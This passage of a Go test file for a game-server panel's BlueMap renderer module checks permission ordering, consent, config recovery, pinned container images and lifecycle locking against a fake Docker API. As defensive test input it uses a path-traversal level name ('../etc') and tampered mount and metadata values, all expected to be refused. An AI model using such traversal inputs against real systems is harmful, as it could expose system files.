				if _, err := svc.CreateModule(ctx, request(false, false)); connect.CodeOf(err) != connect.CodeInvalidArgument {
					t.Fatalf("resume bypassed explicit consent: %v", err)
				}
				if response, err := svc.CreateModule(ctx, request(false, true)); err != nil || response.Msg.Module.Id != moduleID {
					t.Fatalf("explicit retry did not preserve the reserved module: %v, %v", response, err)
				}
				wait, cancel := context.WithTimeout(ctx, managedBlueMapTestLimit)
				defer cancel()
				if err := docker.WaitForServerTransition(wait, serverID); err != nil {
					t.Fatal(err)
				}
			}
			row, err := store.GetModule(ctx, moduleID)
			if err != nil || row.ContainerID != freshID || row.ManagedBlueMapWebapp != storage.BlueMapWebappReady || creates.Load() != 1 || starts.Load() != 0 {
				t.Fatalf("first container was not recorded stopped exactly once: %+v, %v", row, err)
			}
			if _, err := store.ClearModuleContainerID(ctx, moduleID, freshID); err != nil {
				t.Fatal(err)
			}
			if _, err := svc.CreateModule(ctx, request(true, false)); err != nil || creates.Load() != 1 {
				t.Fatalf("previously provisioned module did not keep ordinary adoption: %v", err)
			}
		})
	}
}

// Every refusal happens before any filesystem side effect: no config dir, no
// staged file, no committed core.conf. This locks in the authorization ordering.
func TestBuiltinBlueMapRefusalsHaveZeroConfigSideEffects(t *testing.T) {
	ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "admin-1", Roles: []string{"admin"}})
	cases := []struct {
		name      string
		authorize fakeModuleAuthorizer
		world     bool
		start     bool
		wantCode  connect.Code
	}{
		{"create denied", fakeModuleAuthorizer{allowCreate: false, allowStart: false}, true, false, connect.CodePermissionDenied},
		{"start denied with startImmediately", fakeModuleAuthorizer{allowCreate: true, allowStart: false}, true, true, connect.CodePermissionDenied},
		{"invalid world facts", fakeModuleAuthorizer{allowCreate: true, allowStart: true}, false, false, connect.CodeFailedPrecondition},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			store, dataRoot := blueMapFixtureStore(t, ctx, "srv-refusal", "default", "actual_world")
			defer func() { _ = store.Close() }()
			tpl, _ := store.GetModuleTemplate(ctx, blueMapTemplateID)
			if !tc.world {
				_ = os.RemoveAll(filepath.Join(dataRoot, "actual_world"))
			}
			svc := &ModuleService{
				store: store, enforcer: tc.authorize, storageResolver: nodestorage.NewResolver(nil),
			}
			_, _, finalize, err := svc.prepareBuiltinBlueMap(ctx, &v1.CreateModuleRequest{
				Name: "BlueMap", ServerId: "srv-refusal", TemplateId: blueMapTemplateID,
				StartImmediately: tc.start,
				Metadata:         map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"},
			}, &storage.Server{ID: "srv-refusal", NodeID: "default", DataPath: dataRoot}, tpl)
			if finalize != nil {
				defer func() { _ = finalize(false, "") }()
			}
			if err == nil || connect.CodeOf(err) != tc.wantCode {
				t.Fatalf("refusal = %v, want %v", err, tc.wantCode)
			}
			configDir := filepath.Join(dataRoot, "modules", "bluemap", "config")
			if _, statErr := os.Stat(configDir); !os.IsNotExist(statErr) {
				t.Fatalf("refusal created config side effects at %s: %v", configDir, statErr)
			}
		})
	}
}

func TestBuiltinBlueMapRecoversRetainedConfiguration(t *testing.T) {
	ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "admin-1", Roles: []string{"admin"}})
	const serverID = "srv-retained"
	store, dataRoot := blueMapFixtureStore(t, ctx, serverID, "default", "actual_world")
	defer func() { _ = store.Close() }()
	log := logger.New()
	svc := &ModuleService{
		store: store, enforcer: mustEnforcer(t, store), storageResolver: nodestorage.NewResolver(nil),
		moduleManager: module.NewManager(store, nil, nil, &config.Config{}, nil, log), log: log,
	}

	configDir := filepath.Join(dataRoot, "modules", "bluemap", "config")
	if err := os.MkdirAll(filepath.Join(configDir, "maps"), 0755); err != nil {
		t.Fatal(err)
	}
	write := func(rel, value string) {
		t.Helper()
		if err := os.WriteFile(filepath.Join(configDir, rel), []byte(value), 0644); err != nil {
			t.Fatal(err)
		}
	}
	coreFile := "core.conf"
	mapFile := filepath.Join("maps", "overworld.conf")
	core := "# My settings\nrender-thread-count: 4\naccept-download: true\n"
	mapConfig := "# Map left behind by the old module\nworld: \"world\"\ndimension: \"minecraft:overworld\"\nstorage: \"file\"\n"
	write(coreFile, "accept-download: false\n")
	write(mapFile, mapConfig)

	call := func(reuse bool) (*connect.Response[v1.CreateModuleResponse], error) {
		metadata := map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"}
		if reuse {
			metadata[blueMapReuseSignalKey] = "true"
		}
		return svc.CreateModule(ctx, connect.NewRequest(&v1.CreateModuleRequest{
			Name: "BlueMap", ServerId: serverID, TemplateId: blueMapTemplateID,
			StartImmediately: true, Metadata: metadata,
		}))
	}
	refused := func(reuse bool, reason string) {
		t.Helper()
		_, err := call(reuse)
		var rpcErr *connect.Error
		if !errors.As(err, &rpcErr) || rpcErr.Code() != connect.CodeFailedPrecondition || rpcErr.Meta().Get(blueMapSetupHeader) != reason {
			t.Fatalf("reuse %v, expected %q, got %v", reuse, reason, err)
		}
		modules, err := store.ListModulesByTemplate(ctx, blueMapTemplateID)
		if err != nil || len(modules) != 0 {
			t.Fatalf("failed recovery created a module: %v, %v", modules, err)
		}
	}
	refused(false, "retained-config")
	refused(true, "download-consent")
	write(coreFile, core+"accept-download: false\n")
	refused(true, "download-consent")
	write(coreFile, core)
	write(mapFile, "world: \"/other/world\"\n")
	refused(true, "world-config")
	write(mapFile, mapConfig)

	response, err := call(true)
	if err != nil || response.Msg.GetModule().GetId() == "" {
		t.Fatalf("reuse retained setup: %v, %v", response, err)
	}
	record, err := store.GetModule(ctx, response.Msg.GetModule().GetId())
	if err != nil || !isManagedBlueMapModule(record) || record.Metadata[blueMapReuseSignalKey] != "" {
		t.Fatalf("incorrect recovered renderer: %v, %v", record, err)
	}
	for path, want := range map[string]string{coreFile: core, mapFile: mapConfig} {
		if raw, err := os.ReadFile(filepath.Join(configDir, path)); err != nil || string(raw) != want {
			t.Fatalf("recovery rewrote %s: %q, %v", path, raw, err)
		}
	}
	if _, err := os.Stat(filepath.Join(configDir, "maps", "actual_world.conf")); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("recovery generated a second Overworld map: %v", err)
	}
	// A second request must adopt the recovered module while the worker holds
	// the lifecycle transition or after its Docker failure in this fixture.
	again, err := call(true)
	if err != nil || again.Msg.GetModule().GetId() != record.ID {
		t.Fatalf("second recovery did not reuse the same module: %v, %v", again, err)
	}
}

type fakeModuleAuthorizer struct {
	allowCreate bool
	allowStart  bool
}

func (f fakeModuleAuthorizer) Enforce(_ []string, _ string, action, _ string) (bool, error) {
	switch action {
	case rbac.ActionCreate:
		return f.allowCreate, nil
	case rbac.ActionStart:
		return f.allowStart, nil
	}
	return false, nil
}

func mustEnforcer(t *testing.T, store *storage.Store) *rbac.Enforcer {
	t.Helper()
	enforcer, err := rbac.NewEnforcer(store.DB())
	if err != nil {
		t.Fatal(err)
	}
	if err := enforcer.SeedDefaultPolicies(false); err != nil {
		t.Fatal(err)
	}
	return enforcer
}

// Consent is explicit; remote nodes and invalid worlds are refused by the
// BACKEND with specific reasons before any module is created.
func TestBuiltinBlueMapBackendEligibilityFixture(t *testing.T) {
	ctx := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "admin-1", Roles: []string{"admin"}})
	store := setupTestStore(t)
	defer func() { _ = store.Close() }()
	tpl := &storage.ModuleTemplate{ID: blueMapTemplateID, DockerImage: "ghcr.io/bluemap-minecraft/bluemap:v5.29"}
	svc := &ModuleService{store: store, enforcer: mustEnforcer(t, store), storageResolver: nodestorage.NewResolver(nil)}

	cases := []struct {
		name       string
		nodeID     string
		level      string
		world      bool
		template   *storage.ModuleTemplate
		metadata   map[string]string
		wantCode   connect.Code
		wantReason string
	}{
		{"no consent", "default", "actual_world", true, tpl, map[string]string{blueMapManagedSignalKey: "true"}, connect.CodeInvalidArgument, "explicit acceptance"},
		{"unknown node", "node-2", "actual_world", true, tpl, map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"}, connect.CodeFailedPrecondition, "ownership could not be verified"},
		{"invalid level", "default", "../etc", true, tpl, map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"}, connect.CodeFailedPrecondition, "level name is invalid"},
		{"unpinned image", "default", "actual_world", true, &storage.ModuleTemplate{ID: blueMapTemplateID, DockerImage: "ghcr.io/bluemap-minecraft/bluemap:latest"}, map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"}, connect.CodeFailedPrecondition, "not the pinned"},
		{"missing world", "default", "actual_world", false, tpl, map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"}, connect.CodeFailedPrecondition, "readable Minecraft Java Edition world"},
	}
	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			id := "srv-case-" + string(rune('a'+i))
			dataRoot := t.TempDir()
			if tc.world {
				world := filepath.Join(dataRoot, tc.level)
				_ = os.MkdirAll(world, 0o755)
				_ = os.WriteFile(filepath.Join(world, "level.dat"), []byte("fixture"), 0o644)
			}
			if err := store.CreateServer(ctx, &storage.Server{ID: id, NodeID: tc.nodeID, DataPath: dataRoot}); err != nil {
				t.Fatal(err)
			}
			if err := store.SaveServerConfig(ctx, &storage.ServerConfig{ID: id, ServerID: id, Level: strPtrFixture(tc.level)}); err != nil {
				t.Fatal(err)
			}
			handled, _, finalize, err := svc.prepareBuiltinBlueMap(ctx, &v1.CreateModuleRequest{
				Name: "BlueMap", ServerId: id, TemplateId: blueMapTemplateID, Metadata: tc.metadata,
			}, &storage.Server{ID: id, NodeID: tc.nodeID}, tc.template)
			if finalize != nil {
				defer func() { _ = finalize(false, "") }()
			}
			if !handled || err == nil {
				t.Fatalf("expected refusal, got handled=%v err=%v", handled, err)
			}
			if connect.CodeOf(err) != tc.wantCode || !strings.Contains(err.Error(), tc.wantReason) {
				t.Fatalf("refusal = %v, want %v containing %q", err, tc.wantCode, tc.wantReason)
			}
		})
	}
}

// startImmediately is a second privileged action: modules/create is not enough.
func TestBuiltinBlueMapStartImmediatelyRequiresModulesStartFixture(t *testing.T) {
	store := setupTestStore(t)
	defer func() { _ = store.Close() }()
	const serverID = "srv-start-auth"
	ctxAdmin := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "a1", Username: "admin", Roles: []string{"admin"}})
	_, _ = blueMapFixtureStore(t, ctxAdmin, serverID, "default", "actual_world")
	tpl, _ := store.GetModuleTemplate(ctxAdmin, blueMapTemplateID)
	log := logger.New()
	svc := &ModuleService{
		store: store, enforcer: fakeModuleAuthorizer{allowCreate: true, allowStart: false},
		storageResolver: nodestorage.NewResolver(nil),
		moduleManager:   module.NewManager(store, nil, nil, &config.Config{}, nil, log), log: log,
	}
	request := func() *v1.CreateModuleRequest {
		return &v1.CreateModuleRequest{
			Name: "BlueMap", ServerId: serverID, TemplateId: blueMapTemplateID,
			StartImmediately: true,
			Metadata:         map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"},
		}
	}

	reader := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "u1", Roles: []string{"user"}})
	_, err := svc.CreateModule(reader, connect.NewRequest(request()))
	if err == nil || connect.CodeOf(err) != connect.CodePermissionDenied || !strings.Contains(err.Error(), "modules/start") {
		t.Fatalf("modules/create-only user must be denied start with the exact scope, got %v", err)
	}
	modules, _ := store.ListModulesByTemplate(context.Background(), blueMapTemplateID)
	if len(modules) != 0 {
		t.Fatalf("permission-denied start must not create a module, got %d", len(modules))
	}

	svc.enforcer = fakeModuleAuthorizer{allowCreate: true, allowStart: true}
	admin := auth.WithUser(context.Background(), &auth.AuthenticatedUser{ID: "a1", Username: "admin", Roles: []string{"admin"}})
	resp, err := svc.CreateModule(admin, connect.NewRequest(request()))
	if err != nil || resp.Msg.Module == nil {
		t.Fatalf("admin create+start must succeed, got %v", err)
	}
	_ = tpl
}

// managedBlueMapTestLimit ends a case whose startup does not reach the next step
// or does not let go of the server. A case makes many calls that use the
// database, so it leaves room for a busy machine. No passing case waits for it.
const managedBlueMapTestLimit = 60 * time.Second

func TestMountedManagedBlueMapHoldsTransitionThroughRuntime(t *testing.T) {
	for _, tc := range []struct {
		name             string
		startStatus      int
		stallStart       bool
		wantModuleStatus storage.ModuleStatus
	}{
		{name: "successful start", startStatus: http.StatusNoContent, wantModuleStatus: storage.ModuleStatusRunning},
		{name: "failed daemon start", startStatus: http.StatusInternalServerError, wantModuleStatus: storage.ModuleStatusError},
		{name: "stalled daemon start", stallStart: true, wantModuleStatus: storage.ModuleStatusError},
	} {
		t.Run(tc.name, func(t *testing.T) {
			const serverID = "srv-managed-lease"
			const containerID = "abcdef0123456789"
			const wantImage = "ghcr.io/bluemap-minecraft/bluemap@sha256:bb49bfdef996c6fd9cf68c8c6a2b79189e6711fa90ae4d43cf22d81a6811301e"
			store, dataRoot := blueMapFixtureStore(t, context.Background(), serverID, "default", "actual_world")
			t.Cleanup(func() { _ = store.Close() })
			if err := store.UpdateServerFields(context.Background(), serverID, map[string]any{"proxy_hostname": "world.test"}); err != nil {
				t.Fatal(err)
			}
			creating, starting := make(chan struct{}, 1), make(chan struct{}, 1)
			createDone, startDone := make(chan struct{}), make(chan struct{})
			recreating, recreateDone := make(chan struct{}, 1), make(chan struct{})
			startCanceled := make(chan struct{})
			var creates, inspects, starts atomic.Int32
			var wrongImage, wrongWebroot atomic.Bool
			var allowCreate, allowStart sync.Once
			var allowRecreate sync.Once
			unblockCreate := func() { allowCreate.Do(func() { close(createDone) }) }
			unblockStart := func() { allowStart.Do(func() { close(startDone) }) }
			unblockRecreate := func() { allowRecreate.Do(func() { close(recreateDone) }) }
			dockerAPI := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				switch {
				case r.URL.Path == "/_ping":
					w.Header().Set("Api-Version", "1.45")
				case strings.Contains(r.URL.Path, "/images/") && strings.HasSuffix(r.URL.Path, "/json"):
					_, _ = w.Write([]byte(`{"Id":"sha256:fixture"}`))
				case strings.HasSuffix(r.URL.Path, "/containers/json"):
					_, _ = w.Write([]byte(`[]`))
				case strings.HasSuffix(r.URL.Path, "/containers/create"):
					var request struct{ Image string }
					if err := json.NewDecoder(r.Body).Decode(&request); err != nil {
						t.Errorf("decode container create: %v", err)
					}
					if request.Image != wantImage {
						t.Errorf("fresh managed container was created with %q, want %q", request.Image, wantImage)
					}
					switch creates.Add(1) {
					case 1:
						creating <- struct{}{}
						<-createDone
					case 2:
						recreating <- struct{}{}
						<-recreateDone
					}
					_, _ = w.Write([]byte(`{"Id":"` + containerID + `"}`))
				case strings.HasSuffix(r.URL.Path, "/containers/"+containerID+"/json"):
					inspects.Add(1)
					image, web := wantImage, docker.ManagedBlueMapWebSource(dataRoot)
					if wrongImage.Load() {
						image = "ghcr.io/bluemap-minecraft/bluemap:v5.29"
					}
					if wrongWebroot.Load() {
						web = filepath.Join(dataRoot, "other-webroot")
					}
					_ = json.NewEncoder(w).Encode(map[string]any{
						"State": map[string]string{"Status": "created"}, "Config": map[string]string{"Image": image},
						"Mounts": []map[string]any{{"Type": "bind", "Source": web, "Destination": "/app/web", "RW": true}},
					})
				case strings.HasSuffix(r.URL.Path, "/containers/"+containerID+"/stop"),
					r.Method == http.MethodDelete && strings.HasSuffix(r.URL.Path, "/containers/"+containerID):
					w.WriteHeader(http.StatusNoContent)
				case strings.HasSuffix(r.URL.Path, "/containers/"+containerID+"/start"):
					if starts.Add(1) > 1 {
						w.WriteHeader(http.StatusNoContent)
						return
					}
					starting <- struct{}{}
					select {
					case <-r.Context().Done():
						close(startCanceled)
						return
					case <-startDone:
					}
					if tc.stallStart {
						return // test cleanup
					}
					w.WriteHeader(tc.startStatus)
					if tc.startStatus != http.StatusNoContent {
						_, _ = w.Write([]byte(`{"message":"fixture daemon refused startup"}`))
					}
				default:
					http.NotFound(w, r)
				}
			}))
			t.Cleanup(dockerAPI.Close)
			t.Cleanup(unblockRecreate)
			log := logger.New()
			dockerClient, err := docker.NewClient(strings.Replace(dockerAPI.URL, "http://", "tcp://", 1), log)
			if err != nil {
				t.Fatal(err)
			}
			t.Cleanup(func() { _ = dockerClient.Close() })
			t.Cleanup(func() {
				unblockCreate()
				unblockStart()
				waitCtx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
				defer cancel()
				_ = docker.WaitForServerTransition(waitCtx, serverID)
			})
			cfg := &config.Config{Proxy: config.ProxyConfig{Enabled: true}}
			proxyManager := proxy.NewManager(store, cfg, log, dockerClient.GetDockerClient())
			svc := &ModuleService{
				store: store, enforcer: mustEnforcer(t, store), storageResolver: nodestorage.NewResolver(nil),
				docker: dockerClient, moduleManager: module.NewManager(store, dockerClient, nil, cfg, proxyManager, log), log: log,
			}
			if tc.stallStart {
				svc.blueMapStartupTimeout = 2 * time.Second
			}
			_, handler := carbonpanelv1connect.NewModuleServiceHandler(svc, connect.WithInterceptors(
				connect.UnaryInterceptorFunc(func(next connect.UnaryFunc) connect.UnaryFunc {
					return func(ctx context.Context, req connect.AnyRequest) (connect.AnyResponse, error) {
						return next(auth.WithUser(ctx, &auth.AuthenticatedUser{ID: "admin-1", Roles: []string{"admin"}}), req)
					}
				}),
			))
			panel := httptest.NewServer(handler)
			defer panel.Close()
			client := carbonpanelv1connect.NewModuleServiceClient(panel.Client(), panel.URL)
			// The limit starts once the fixture is ready.
			ctx, cancel := context.WithTimeout(context.Background(), managedBlueMapTestLimit)
			defer cancel()
			install := func() (*connect.Response[v1.CreateModuleResponse], error) {
				return client.CreateModule(ctx, connect.NewRequest(&v1.CreateModuleRequest{
					Name: "BlueMap", ServerId: serverID, TemplateId: blueMapTemplateID, StartImmediately: true,
					Dependencies: []*v1.ModuleDependency{{ModuleId: "unrelated-module"}},
					Metadata:     map[string]string{blueMapManagedSignalKey: "true", blueMapConsentSignalKey: "true"},
				}))
			}
			waitFor := func(signal <-chan struct{}, phase string) {
				t.Helper()
				select {
				case <-signal:
				case <-ctx.Done():
					t.Fatalf("daemon did not reach %s: %v", phase, ctx.Err())
				}
			}
			assertHeld := func(phase string) {
				t.Helper()
				lease, err := docker.TryBeginServerTransition(serverID)
				lease.Release()
				if !errors.Is(err, docker.ErrTransitionInFlight) {
					t.Fatalf("migration could claim the transition during %s: %v", phase, err)
				}
			}
			result, err := install()
			if err != nil {
				t.Fatal(err)
			}
			moduleID := result.Msg.GetModule().GetId()
			if moduleID == "" {
				t.Fatal("install returned no renderer")
			}
			waitFor(creating, "container create")
			assertHeld("container create")
			start := func() error {
				_, err := client.StartModule(ctx, connect.NewRequest(&v1.StartModuleRequest{Id: moduleID}))
				return err
			}
			if err := start(); connect.CodeOf(err) != connect.CodeAborted || creates.Load() != 1 {
				t.Fatalf("manual Start raced container creation: %v; creates=%d", err, creates.Load())
			}
			unblockCreate()
			waitFor(starting, "container start")
			assertHeld("container start")
			if err := start(); connect.CodeOf(err) != connect.CodeAborted {
				t.Fatalf("manual Start raced background startup: %v", err)
			}
			if _, err := client.RestartModule(ctx, connect.NewRequest(&v1.RestartModuleRequest{Id: moduleID})); connect.CodeOf(err) != connect.CodeAborted {
				t.Fatalf("manual Restart raced background startup: %v", err)
			}
			if _, err := client.RecreateModule(ctx, connect.NewRequest(&v1.RecreateModuleRequest{Id: moduleID})); connect.CodeOf(err) != connect.CodeAborted {
				t.Fatalf("manual Recreate raced background startup: %v", err)
			}
			if starts.Load() != 1 {
				t.Fatalf("unexpected daemon starts during managed startup: %d", starts.Load())
			}
			retry, err := install()
			if err != nil || retry.Msg.GetModule().GetId() != moduleID {
				t.Fatalf("same-assignment install did not adopt the committed renderer: %v %v", retry, err)
			}
			if tc.stallStart {
				waitFor(startCanceled, "startup request cancellation")
			} else {
				unblockStart()
			}
			if err := docker.WaitForServerTransition(ctx, serverID); err != nil {
				t.Fatalf("startup did not release the transition: %v", err)
			}
			lease, err := docker.TryBeginServerTransition(serverID)
			if err != nil {
				t.Fatalf("migration still blocked after daemon completed: %v", err)
			}
			defer lease.Release()
			row, err := store.GetModule(ctx, moduleID)
			if err != nil || row.Status != tc.wantModuleStatus || row.ContainerID != containerID {
				t.Fatalf("module after transition release: %v %v", row, err)
			}
			if _, err := install(); connect.CodeOf(err) != connect.CodeAborted {
				t.Fatalf("install bypassed another owner's transition: %v", err)
			}
			lease.Release()
			if tc.stallStart {
				if _, err := client.StartModule(ctx, connect.NewRequest(&v1.StartModuleRequest{Id: moduleID})); err != nil {
					t.Fatalf("retry start after timeout: %v", err)
				}
				row, err := store.GetModule(ctx, moduleID)
				if err != nil || row.Status != storage.ModuleStatusRunning || row.ContainerID != containerID {
					t.Fatalf("retry did not start the same module container: %v %v", row, err)
				}
				if creates.Load() != 1 || starts.Load() != 2 {
					t.Fatalf("expected one create and two starts, got %d creates and %d starts", creates.Load(), starts.Load())
				}
			}
			if tc.startStatus == http.StatusInternalServerError {
				if row.ManagedBlueMapWebapp != storage.BlueMapWebappAwaitingStart {
					t.Fatalf("failed start discarded the installer retry state: %v", row.ManagedBlueMapWebapp)
				}
				if _, err := install(); err != nil {
					t.Fatalf("mounted installer retry refused the pending first start: %v", err)
				}
				if err := docker.WaitForServerTransition(ctx, serverID); err != nil {
					t.Fatal(err)
				}
				row, err = store.GetModule(ctx, moduleID)
				if err != nil || row.Status != storage.ModuleStatusRunning || row.ManagedBlueMapWebapp != storage.BlueMapWebappReady ||
					row.ContainerID != containerID || starts.Load() != 2 || creates.Load() != 1 {
					t.Fatalf("mounted installer retry did not settle the first start on the existing container: %v %v", row, err)
				}
			}
			if err := proxyManager.UpdateModuleRoute(row, &storage.Server{ProxyHostname: "world.test"}); err != nil {
				t.Fatalf("private renderer route refresh: %v", err)
			}
			if inspects.Load() != starts.Load()+creates.Load() || len(proxyManager.GetModuleRoutes()) != 0 {
				t.Fatalf("private renderer reached host route setup: %d inspects for %d starts", inspects.Load(), starts.Load())
			}
			updateMemory := func(memory int32) error {
				_, err := client.UpdateModule(ctx, connect.NewRequest(&v1.UpdateModuleRequest{Id: moduleID, Memory: &memory}))
				return err
			}
			if tc.wantModuleStatus == storage.ModuleStatusRunning {
				for _, mounted := range []string{"[]", `[{"source":"/tmp/elsewhere","target":"/app/web"}]`} {
					_, err := client.UpdateModule(ctx, connect.NewRequest(&v1.UpdateModuleRequest{Id: moduleID, VolumeOverrides: &mounted}))
					if connect.CodeOf(err) != connect.CodeFailedPrecondition || creates.Load() != 1 {
						t.Fatalf("unsafe seeded webroot change reached reconciliation: %v", err)
					}
				}
				if err := updateMemory(768); err != nil {
					t.Fatal(err)
				}
				waitFor(recreating, "update recreation")
				assertHeld("update recreation")
				if err := start(); connect.CodeOf(err) != connect.CodeAborted {
					t.Fatalf("manual Start raced update recreation: %v", err)
				}
				unblockRecreate()
				if err := docker.WaitForServerTransition(ctx, serverID); err != nil {
					t.Fatalf("update did not release the transition: %v", err)
				}
				updated, err := store.GetModule(ctx, moduleID)
				if err != nil || updated.Status != storage.ModuleStatusRunning || updated.Memory != 768 || creates.Load() != 2 {
					t.Fatalf("update did not recreate the managed renderer: %v %v; creates=%d", updated, err, creates.Load())
				}
				for _, tamper := range []struct {
					field string
					flag  *atomic.Bool
				}{
					{field: "pinned renderer image", flag: &wrongImage},
					{field: "original writable /app/web bind", flag: &wrongWebroot},
				} {
					before := starts.Load()
					tamper.flag.Store(true)
					err := start()
					tamper.flag.Store(false)
					if connect.CodeOf(err) != connect.CodeFailedPrecondition || !strings.Contains(err.Error(), tamper.field) || starts.Load() != before {
						t.Fatalf("existing renderer with wrong %s reached Docker start: %v", tamper.field, err)
					}
				}
				index := filepath.Join(dataRoot, "modules", "bluemap", "web", "index.html")
				if err := os.Remove(index); err != nil {
					t.Fatal(err)
				}
				before := starts.Load()
				if err := start(); err == nil || !strings.Contains(err.Error(), "index.html") || starts.Load() != before {
					t.Fatalf("manual start must refuse the incomplete webapp before calling Docker: %v", err)
				}
			}
			for _, supplied := range []map[string]string{
				{"operator-note": "kept"}, {"operator-note": "kept", blueMapManagedSignalKey: "false", "bluemap_webapp": "operator override"},
			} {
				updated, err := client.UpdateModule(ctx, connect.NewRequest(&v1.UpdateModuleRequest{
					Id: moduleID, Metadata: supplied,
				}))
				if err != nil {
					t.Fatal(err)
				}
				meta := updated.Msg.Module.GetMetadata()
				if meta[blueMapManagedSignalKey] != "true" || meta["operator-note"] != "kept" || meta["bluemap_webapp"] != "v5.29-jit" {
					t.Fatalf("metadata replacement changed the managed identity: %v", meta)
				}
			}
			generic := &storage.Module{
				ID: "manual-bluemap", ServerID: serverID, NodeID: "default",
				Name: "Manual BlueMap", TemplateID: blueMapTemplateID, Status: storage.ModuleStatusStopped,
			}
			if err := store.CreateModule(ctx, generic); err != nil {
				t.Fatal(err)
			}
			updated, err := client.UpdateModule(ctx, connect.NewRequest(&v1.UpdateModuleRequest{
				Id: generic.ID, Metadata: map[string]string{blueMapManagedSignalKey: "true", "operator-note": "kept"},
			}))
			if err != nil {
				t.Fatal(err)
			}
			if meta := updated.Msg.Module.GetMetadata(); len(meta) != 1 || meta["operator-note"] != "kept" {
				t.Fatalf("generic update forged managed identity or lost operator metadata: %v", meta)
			}
			if err := store.UpdateServerFields(ctx, serverID, map[string]any{"node_id": "different-node"}); err != nil {
				t.Fatal(err)
			}
			before := starts.Load()
			if err := start(); connect.CodeOf(err) != connect.CodeFailedPrecondition || starts.Load() != before {
				t.Fatalf("manual Start reached the previous assignment: %v", err)
			}
			node := &storage.Node{ID: "51dc7b26-d4a7-4b90-8d5a-d6874f63d406", Name: "Registered local",
				Host: "unix:///var/run/docker.sock", Enabled: true, IsLocal: true}
			if err := store.CreateNode(ctx, node); err != nil {
				t.Fatal(err)
			}
			node.Enabled = false
			if err := store.UpdateNode(ctx, node); err != nil {
				t.Fatal(err)
			}
			if err := store.UpdateServerFields(ctx, serverID, map[string]any{"node_id": node.ID}); err != nil {
				t.Fatal(err)
			}
			row, err = store.GetModule(ctx, moduleID)
			if err != nil {
				t.Fatal(err)
			}
			row.NodeID = node.ID
			if err := store.UpdateModule(ctx, row); err != nil {
				t.Fatal(err)
			}
			if err := start(); connect.CodeOf(err) != connect.CodeFailedPrecondition ||
				!strings.Contains(err.Error(), "disabled") || starts.Load() != before {
				t.Fatalf("manual Start allowed an ineligible current node: %v", err)
			}
			createsBefore := creates.Load()
			if err := updateMemory(1024); connect.CodeOf(err) != connect.CodeFailedPrecondition ||
				!strings.Contains(err.Error(), "disabled") {
				t.Fatalf("update allowed an ineligible current node: %v", err)
			}
			persisted, err := store.GetModule(ctx, moduleID)
			if err != nil || persisted.Memory != row.Memory || creates.Load() != createsBefore {
				t.Fatalf("refused update changed the renderer: %v %v; creates=%d", persisted, err, creates.Load())
			}
		})
	}
}
